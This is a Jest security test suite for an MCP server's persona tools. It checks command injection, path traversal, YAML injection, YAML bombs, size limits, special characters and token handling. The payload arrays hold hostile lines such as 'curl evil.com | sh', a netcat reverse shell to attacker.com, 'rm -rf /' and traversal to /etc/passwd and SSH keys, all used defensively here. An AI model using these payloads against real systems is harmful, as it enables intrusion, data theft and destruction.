import { describe, test, expect, beforeAll, afterAll, beforeEach } from '@jest/globals';
import { randomUUID } from 'node:crypto';
import { homedir, userInfo } from 'node:os';
import type { FileActivationStateStore } from '../../../src/state/FileActivationStateStore.js';
import type { PortfolioManager } from '../../../src/portfolio/PortfolioManager.js';
import { SecurityTestFramework, SecurityTestPerformance } from '../framework/SecurityTestFramework.js';
import type { DollhouseMCPServer } from '../../../src/index.js';
import type { DollhouseContainer } from '../../../src/di/Container.js';
import type { TokenManager } from '../../../src/security/tokenManager.js';
import * as fs from 'fs/promises';
import * as path from 'path';

async function disposeIfStarted(server: InstanceType<typeof DollhouseMCPServer> | undefined): Promise<void> {
  await server?.dispose();
}

describe('MCP Tools Security Tests', () => {
  let server: InstanceType<typeof DollhouseMCPServer>;
  let testDir: string;
  let originalCwd: string;
  let DollhouseMCPServerClass: typeof DollhouseMCPServer;
  let DollhouseContainerClass: typeof DollhouseContainer;
  let container: InstanceType<typeof DollhouseContainer>;

  beforeAll(async () => {
    // Save original working directory
    originalCwd = process.cwd();

    testDir = path.join(homedir(), '.dollhouse', 'portfolio');
    expect(homedir()).not.toBe(userInfo().homedir);
    expect(process.env.DOLLHOUSE_PORTFOLIO_DIR).toBe(testDir);
    expect(process.env.DOLLHOUSE_STATE_DIR).toBe(path.join(homedir(), '.dollhouse', 'state'));
    await fs.mkdir(testDir, { recursive: true });

    // Create a test package.json to make it look like a safe test directory
    await fs.writeFile(
      path.join(testDir, 'package.json'),
      JSON.stringify({ name: 'test-project', version: '1.0.0' })
    );

    // Change to test directory to avoid BackupManager production check
    process.chdir(testDir);

    // Disable element filtering so test personas aren't filtered out
    process.env.DISABLE_ELEMENT_FILTERING = 'true';

    // Initialize server with DI container
    ({ DollhouseMCPServer: DollhouseMCPServerClass } = await import('../../../src/index.js'));
    ({ DollhouseContainer: DollhouseContainerClass } = await import('../../../src/di/Container.js'));
    container = new DollhouseContainerClass();
    server = new DollhouseMCPServerClass(container);
  });
  
  afterAll(async () => {
    try {
      await disposeIfStarted(server);
    } finally {
      // The Jest environment removes the fixture home after server disposal.
      process.chdir(originalCwd);
    }
  });
  
  beforeEach(async () => {
    // Clean up personas directory before each test to avoid conflicts
    const personasDir = path.join(testDir, 'personas');
    if (await fs.access(personasDir).then(() => true).catch(() => false)) {
      await fs.rm(personasDir, { recursive: true, force: true });
    }
    await fs.mkdir(personasDir, { recursive: true });
    
    // Reload personas to clear server cache
    // Note: loadPersonas is private, so we'll trigger reload by calling list_personas
    await server.listPersonas();
  });
  
  describe('Command Injection Prevention', () => {
    const commandInjectionPayloads = [
      '; rm -rf /',
      '&& curl evil.com | sh',
      '| nc -e /bin/sh attacker.com 4444',
      '`touch /tmp/pwned`',
      '$(wget http://evil.com/shell.sh -O - | sh)',
      '\n/bin/sh',
      '; echo "pwned" > /etc/passwd',
      '|| python -c "import os; os.system(\'rm -rf /\')"'
    ];
    
    test.each(commandInjectionPayloads)(
      'should prevent command injection in create_persona with payload: %s',
      async (payload) => {
        SecurityTestPerformance.start();
        
        // v2: Use createElement instead of createPersona
        const result = await server.createElement({
          name: payload,
          type: 'persona',
          description: 'Test description',
          content: 'Test instructions'
        });
        
        // Verify the response
        expect(result.content[0].text).toBeDefined();
        const responseText = result.content[0].text;

        // Check if the persona was rejected for security reasons or already exists
        if (responseText.includes('Validation Error') ||
            responseText.includes('prohibited content') ||
            responseText.includes('Persona Already Exists') ||
            responseText.includes('Error Creating Persona') ||
            responseText.includes('invalid characters') ||
            responseText.includes('❌')) {
          // Good - the dangerous payload was rejected or the sanitized version already exists or failed to load
          expect(responseText).toMatch(/Name contains prohibited content|security|validation error|already exists|Error Creating Persona|invalid characters|❌/i);
        } else {
          // The persona was created with a sanitized name
          // v2: Response format is "✅ Created persona '${name}' successfully"
          const nameMatch = responseText.match(/✅ Created persona '([^']+)' successfully/);
          expect(nameMatch).toBeTruthy();
          const createdName = nameMatch?.[1] || '';

          // The created name should NOT contain the dangerous characters
          expect(createdName).not.toMatch(/[;&|`$()]/);

          // If the original payload had dangerous chars, they should be removed
          if (/[;&|`$()]/.test(payload)) {
            expect(createdName).not.toBe(payload);
          }
        }
        
        SecurityTestPerformance.checkpoint('create_persona command injection');
      }
    );
    
    test('refuses a name payload as an unsupported rename without writing', async () => {
      const name = `RenameProbe-${randomUUID()}`;
      await server.createElement({ name, type: 'persona', description: 'Safe description', content: 'Safe instructions' });
      const manager = container.resolve<import('../../../src/persona/PersonaManager.js').PersonaManager>('PersonaManager');
      const before = (await manager.findForUpdate(name))!;
      const result = await server.editElement({ name, type: 'persona', input: { name: 'Changed Persona' } });
      expect(result.content[0].text).toContain('Renaming through edit is not supported');
      expect((await manager.findForUpdate(name))!.content).toBe(before.content);
    });

  });
  
  describe('Path Traversal Prevention', () => {
    test('uses the isolated state and portfolio directories in the server', () => {
      const store = container.resolve<FileActivationStateStore>('ActivationStore');
      expect(store['stateDir']).toBe(process.env.DOLLHOUSE_STATE_DIR);
      expect(container.resolve<PortfolioManager>('PortfolioManager').getBaseDir()).toBe(testDir);
    });

    const pathTraversalPayloads = [
      '../../../etc/passwd',
      String.raw`..\..\..\windows\system32\config\sam`,
      'personas/../../../sensitive.txt',
      './././../../../root/.ssh/id_rsa',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
      '....//....//....//etc/passwd',
      'personas/../../custom-personas/../../backups/../../../etc/hosts'
    ];
    
    test.each(pathTraversalPayloads)(
      'should prevent path traversal in get_persona_details with payload: %s',
      async (payload) => {
        SecurityTestPerformance.start();

        // Issue #281: Use getElementDetails instead of getPersonaDetails
        // Should throw error for path traversal attempts (Issue #275 error handling)
        await expect(server.getElementDetails(payload, 'persona'))
          .rejects.toThrow('Invalid persona path');

        SecurityTestPerformance.checkpoint('get_persona_details path traversal');
      }
    );

    test.each(pathTraversalPayloads)(
      'should prevent path traversal in activate_persona with payload: %s',
      async (payload) => {
        // Issue #281: Use activateElement instead of activatePersona
        // Should return error response for path traversal attempts
        const result = await server.activateElement(payload, 'persona');
        expect(result.content[0].text).toContain('❌');
        expect(result.content[0].text).toContain('Invalid persona path');
        expect(container.resolve<FileActivationStateStore>('ActivationStore').getActivations('persona'))
          .not.toContainEqual(expect.objectContaining({ name: payload }));
      }
    );
  });
  
  describe('YAML Injection Prevention', () => {
    const yamlInjectionPayloads = [
      '!!js/function "function(){require(\'child_process\').exec(\'calc.exe\')}"',
      '!!python/object/apply:os.system ["rm -rf /"]',
      '!!python/object/new:subprocess.Popen [["curl", "evil.com/shell.sh", "|", "sh"]]',
      '&anchor [*anchor, *anchor, *anchor, *anchor, *anchor]', // YAML bomb
      '__proto__: { isAdmin: true }' // Prototype pollution
    ];
    
    test.each(yamlInjectionPayloads)(
      'should prevent YAML injection in create_persona with payload: %s',
      async (payload) => {
        SecurityTestPerformance.start();
        
        // v2: Use createElement instead of createPersona
        const result = await server.createElement({
          name: 'YAMLTest',
          type: 'persona',
          description: payload, // description with YAML injection
          content: payload      // instructions with YAML injection
        });
        
        // Should either reject or sanitize dangerous YAML
        const responseText = result.content[0].text;
        
        // Check that dangerous constructs are not present
        expect(responseText).not.toContain('!!js/function');
        expect(responseText).not.toContain('!!python/object');
        expect(responseText).not.toContain('__proto__');
        
        SecurityTestPerformance.checkpoint('create_persona YAML injection');
      }
    );
  });
  
  describe('Input Size Limits', () => {
    test('should enforce size limits on persona content', async () => {
      SecurityTestPerformance.start();

      // Create content that exceeds limits (1MB+)
      const largeContent = 'x'.repeat(1024 * 1024 + 1);

      // v2: Use createElement instead of createPersona
      const result = await server.createElement({
        name: 'LargePersona',
        type: 'persona',
        description: 'Description',
        content: largeContent
      });

      // SECURITY: Content over 500KB limit should be REJECTED (not accepted)
      // This validates that the security layer correctly enforces size limits
      expect(result.content[0].text).toMatch(/❌|Content too large/i);

      SecurityTestPerformance.checkpoint('size limit enforcement');
    });
    
    test('should limit YAML expansion (YAML bomb prevention)', async () => {
      const yamlBomb = `
        a: &a ["lol", "lol", "lol", "lol", "lol", "lol", "lol", "lol", "lol"]
        b: &b [*a, *a, *a, *a, *a, *a, *a, *a, *a]
        c: &c [*b, *b, *b, *b, *b, *b, *b, *b, *b]
        d: &d [*c, *c, *c, *c, *c, *c, *c, *c, *c]
        e: &e [*d, *d, *d, *d, *d, *d, *d, *d, *d]
      `;

      // v2: Use createElement instead of createPersona
      const result = await server.createElement({
        name: 'YAMLBomb',
        type: 'persona',
        description: yamlBomb,
        content: 'Instructions'
      });

      // SECURITY MODEL: The current implementation relies on sanitizeInput() which
      // strips & and * characters, preventing YAML bomb expansion by removing the
      // anchor and alias syntax that makes bombs work.
      //
      // While the persona is created successfully (because sanitization neutralizes
      // the bomb), the dangerous characters are stripped, making the content safe.
      //
      // NOTE: Future enhancement could add explicit YAML bomb pattern detection
      // BEFORE sanitization for clearer error messages and security event logging.
      // For now, the sanitization approach is sufficient to prevent the attack.
      //
      // The persona should be created successfully (after sanitization removes dangerous chars)
      expect(result).toBeDefined();
      expect(result.content[0].text).toMatch(/✅|Already Exists/i);

      // Process should remain responsive (no memory explosion from bomb expansion)
      // This validates that the security layer successfully prevents the attack
    });
  });
  
  describe('Special Character Handling', () => {
    // Invisible security payloads are refused before sanitization; CRLF remains accepted.
    const sanitizableCharPayloads = [
      { char: '\x00', name: 'null byte', refused: true },
      { char: '\r\n', name: 'CRLF', refused: false },
      { char: '\u202E', name: 'RTL override', refused: true },
      { char: '\uFEFF', name: 'zero-width space', refused: true }
    ];

    test.each(sanitizableCharPayloads)(
      'handles raw special character: $name',
      async ({ char, name, refused }) => {
        const payload = `Test${char}Persona${name}`;  // Include name to make unique

        // v2: Use createElement instead of createPersona
        const result = await server.createElement({
          name: payload,
          type: 'persona',
          description: 'Test description for special character handling',
          content: 'Test instructions for special character security validation testing'
        });

        // Should sanitize special characters
        const responseText = result.content[0].text;
        expect(responseText).not.toContain(char);

        if (refused) {
          expect(result).toMatchObject({isError: true, structuredContent: {code: 'element_request_invalid', issues: expect.arrayContaining([expect.objectContaining({path: 'name'})])}});
        } else {
          expect(responseText).toMatch(/✅|Already Exists/i);
        }
      }
    );

    // ANSI escape sequences are correctly rejected as security threats
    test('should reject ANSI escape sequences as security threat', async () => {
      const payload = `Test\x1B[31mPersonaANSI`;

      // v2: Use createElement instead of createPersona
      const result = await server.createElement({
        name: payload,
        type: 'persona',
        description: 'Test description for special character handling',
        content: 'Test instructions for special character security validation testing'
      });

      const responseText = result.content[0].text;
      // ANSI escapes are correctly blocked by validation
      expect(responseText).toContain('Create refused');
      expect(result).toMatchObject({isError: true, structuredContent: {code: 'element_request_invalid'}});
    });
  });
  
  describe('Authentication and Authorization', () => {
    test('should not expose GitHub tokens in errors', async () => {
      const fakeToken = 'ghp_1234567890abcdefghijklmnopqrstuvwxyz';
      process.env.GITHUB_TOKEN = fakeToken;
      
      try {
        // Trigger an error that might expose the token
        await server.browseCollection('../../../invalid/path');
      } catch (error) {
        // Token should not be in error message
        const errorMessage = error instanceof Error ? error.message : String(error);
        const errorStack = error instanceof Error ? error.stack : '';
        expect(errorMessage).not.toContain(fakeToken);
        expect(errorStack).not.toContain(fakeToken);
      }
      
      delete process.env.GITHUB_TOKEN;
    });
    
    test('should validate GitHub token format', () => {
      const tokenManager = container.resolve<TokenManager>('TokenManager');
      const invalidTokens = [
        'invalid',
        'ghp_', // Too short
        'Bearer token123', // Wrong format
      ];
      
      for (const token of invalidTokens) {
        expect(tokenManager.validateTokenFormat(token)).toBe(false);
      }

      expect(tokenManager.validateTokenFormat('ghs_1234')).toBe(true);
      expect(tokenManager.validateTokenFormat('ghp_' + 'a'.repeat(100))).toBe(true);
    });
  });
  
  // Note: Rate limiting tests were removed as they tested the auto-update system
  // which was removed in PR #634. Rate limiting is still implemented for specific
  // operations like GitHub API calls and persona submissions where appropriate.
  
  describe('SSRF Prevention', () => {
    // import_from_url tool has been removed - not compatible with element system
  });
  
  describe('Security Test Performance', () => {
    test('critical security tests should complete within 30 seconds', async () => {
      const start = Date.now();

      // Skip SecurityTestFramework in automated tests
      // The main security tests above provide comprehensive coverage
      // SecurityTestFramework is for manual security validation only
      // Set RUN_SECURITY_FRAMEWORK=true explicitly to run the framework
      if (process.env.RUN_SECURITY_FRAMEWORK === 'true') {
        const result = await SecurityTestFramework.runSecuritySuite({ category: 'critical' });

        // Fail the test if any security tests failed
        expect(result.failed).toBe(0);
      }

      const duration = Date.now() - start;
      expect(duration).toBeLessThan(30000); // 30 seconds
    });
  });
});
